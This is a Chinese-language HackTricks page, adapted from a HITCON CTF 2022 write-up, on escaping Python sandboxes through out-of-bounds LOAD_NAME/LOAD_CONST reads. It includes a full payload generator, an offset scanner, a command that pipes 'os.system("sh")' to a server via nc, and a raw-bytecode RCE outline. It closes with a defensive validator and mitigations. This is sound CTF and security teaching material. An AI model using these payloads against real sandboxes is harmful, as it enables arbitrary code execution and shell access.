# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>LOAD_NAME / LOAD_CONST 操作码越界读取

{{#include ../../../banners/hacktricks-training.md}}

本页改编自 Splitline 的 HITCON CTF 2022 “V O I D” 原始题解和利用链。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>简而言之 <a href="#tldr-2" id="tldr-2"></a>

`LOAD_NAME` 或 `LOAD_CONST` 操作数可以越界读取经过刻意缩短的 `co_names` 或 `co_consts` 元组。在这道挑战中，会使用不可达的虚拟名称，直到附近条目中出现有用的属性，例如 `__getattribute__`。<sup>[[1]](#references)</sup>

剩余的 payload 会重用这个找回的名称来构造沙箱逃逸。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>概述 <a href="#overview-1" id="overview-1"></a>

挑战包装器很简短，会先编译一个表达式，再对其求值：<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

输入会被编译为 Python 代码对象，然后包装器会在调用 `eval` 之前，将其 `co_consts` 和 `co_names` 替换为空元组。<sup>[[1]](#references)[[5]](#references)</sup>

任何仍会索引这些表之一的生成指令，都可能导致解释器崩溃，或者暴露相邻对象的指针，具体取决于构建方式。<sup>[[1]](#references)</sup>

### 越界读取 <a href="#out-of-bound-read" id="out-of-bound-read"></a>

段错误是如何发生的？

对于 `[a, b, c]` 这样的列表表达式，编译器会生成操作数连续的 `LOAD_NAME` 指令：<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

如果将 `co_names` 替换为 `()`，字节码仍然携带 `LOAD_NAME 2`；因此，未经检查的元组访问可能会获取元组之外的指针，而不是引发 `IndexError`。<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` 和 `LOAD_CONST` 是这里的核心原语：它们的整数操作数分别选择 `co_names` 和 `co_consts` 中的条目。<sup>[[1]](#references)[[2]](#references)</sup>

在 CPython 的分派过程中，`LOAD_CONST` 会获取所选的元组条目并将其压入栈中；发布版本使用未经检查的元组访问器：<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

在目标解释器上逐步增加 `LOAD_NAME` 操作数，以映射有用的条目。Splitline 在挑战环境中观察到有用偏移量大于 700，但布局因构建而异；调试器可以帮助检查周围的内存。<sup>[[1]](#references)</sup>

### 生成 Exploit <a href="#generating-the-exploit" id="generating-the-exploit"></a>

一旦某个偏移量能得到有用的名称，就将越界查找放在不可达表达式中，并从可达的属性访问中引用同一个 `co_names` 槽位。<sup>[[1]](#references)</sup>

例如，如果偏移量 5 得到 `__getattribute__`，则将该名称保留在槽位 5 中，同时让 false 分支执行有用的查找：<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> 恢复出的文本不必是 `__getattribute__`；任何可用于承载 payload 的标识符都可以占据该槽位。<sup>[[1]](#references)</sup>

编译器会为同一名称的重复出现复用 `co_names` 槽位，反汇编结果对此有所展示：<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

由于 `LOAD_ATTR` 也通过 `co_names` 解析其名称，因此可达分支可以复用该槽位；较新版本 CPython 中的打包操作数将在下面的版本说明中介绍。<sup>[[1]](#references)[[2]](#references)</sup>

无需使用常量即可通过布尔表达式合成较小的非负整数：<sup>[[1]](#references)</sup>

- 0：not \[\[]]
- 1：not \[]
- 2：(not \[]) + (not \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>利用脚本 <a href="#exploit-script-1" id="exploit-script-1"></a>

原始利用使用名称而非常量，以满足挑战的长度限制。<sup>[[1]](#references)</sup>

此辅助函数通过构造一个 `co_names` 元组为空的代码对象，扫描候选名称偏移量。<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

下面的生成器将恢复出的偏移量映射到名称，并生成源代码级载荷。<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

从较高层面来看，生成的载荷会获取某个函数的全局变量，恢复 `builtins`，并调用 `eval(input())`。<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="版本说明和受影响的-opcodepython-311313"></span><span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>版本说明与受影响的操作码（Python 3.11–3.13）

- 在 CPython 3.11–3.13 中，指令仍使用整数操作数来索引代码对象的常量表和名称表。如果任一元组短于被引用的索引，未经检查的访问可能会读取相邻的对象指针，并导致崩溃或对其进行操作；具体行为取决于解释器构建版本。<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` 和（3.12+）`RETURN_CONST consti` 会读取 `co_consts[consti]`。<sup>[[2]](#references)</sup>
  - 直接使用名称表的操作码包括 `LOAD_NAME`、`STORE_NAME`、`DELETE_NAME`、`STORE_GLOBAL`、`DELETE_GLOBAL`、`IMPORT_NAME`、`IMPORT_FROM`、`STORE_ATTR`、`DELETE_ATTR`，以及（3.12+）`LOAD_FROM_DICT_OR_GLOBALS`。<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` 和 `LOAD_ATTR namei` 使用 `co_names[namei >> 1]`；最低位控制文档所述的 NULL/方法行为。（3.12+）`LOAD_SUPER_ATTR namei` 使用 `co_names[namei >> 2]`，并将两个标志打包到其低位中。<sup>[[2]](#references)</sup>
- Python 3.11+ 引入了自适应/内联缓存，在指令之间添加隐藏的 `CACHE` 条目。构造 `co_code` 时，手工编写的字节码必须考虑这些条目。<sup>[[2]](#references)</sup>

实际影响：字节码布局和恢复出的偏移量因发行版本和构建版本而异。在依赖该技术之前，请针对目标 CPython 版本测试该技术以及任何生成的有效载荷。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="用于查找有用-oob-索引的快速-scanner兼容-311312"></span><span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>实用的越界索引快速扫描器（兼容 3.11+/3.12+）

如果你更倾向于直接从字节码而非高级源代码中探测有趣的对象，可以生成最小代码对象并对索引进行暴力搜索。下面的辅助工具会根据目标解释器的 `dis` 元数据插入内联缓存。<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

注释
- 若要探测名称，请将 `LOAD_CONST` 替换为 `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR`，并调整栈的使用方式以及目标 opcode 的打包操作数。<sup>[[2]](#references)</sup>
- 如有需要，可使用 `EXTENDED_ARG` 或多个字节的 `arg` 来访问索引 >255。此辅助函数只会输出操作数的低位字节，因此较大的索引需要原始字节构造或多次加载。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="仅使用-bytecode-的最小-rce-模式co_consts-oob--builtins--evalinput"></span><span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>最简纯字节码 RCE 模式（co_consts 越界读取 → builtins → eval/input）

一旦确定某个 `co_consts` 索引解析为 builtins 模块，就可以通过操纵栈，在不使用 `co_names` 的情况下重建 `eval(input())`。官方 B01lers CTF 2024 的 `awpcode` 资料记录了同一种越界读取模式。<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

当挑战允许你直接控制 `co_code`，同时强制 `co_consts=()` 和 `co_names=()` 时，这种仅使用栈的方案很有用；它无需源代码层面的技巧，并且可以通过使用字节码栈操作和元组构造器来缩小 payload。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sandboxes-的防御检查与缓解措施"></span><span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>沙箱的防御性检查与缓解措施

如果你正在编写一个会编译或执行不可信代码的 Python 沙箱，不要依赖 CPython 对字节码使用的元组索引进行边界检查。在执行代码对象之前验证它们。<sup>[[2]](#references)[[3]](#references)</sup>

实用验证器（拒绝对 co_consts/co_names 的越界访问）。<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

其他缓解措施建议
- 不要允许对不可信输入任意调用 `CodeType.replace(...)`，或者对生成的代码对象添加严格的结构检查。
- 考虑在单独的进程中运行不可信代码，并使用操作系统级沙箱（seccomp、作业对象、容器），而不是依赖 CPython 语义。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Splitline 的 HITCON CTF 2022 writeup《V O I D》（这一技术及其高层级利用链的起源）](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Python 3.13 `dis` 文档（字节码索引、打包的名称操作数和内联缓存）](https://docs.python.org/3.13/library/dis.html)
- [3] [CPython 3.13.5 元组访问宏（`GETITEM`）](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [B01lers CTF 2024 `awpcode` 挑战 writeup（CygnusX）](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API：代码对象](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
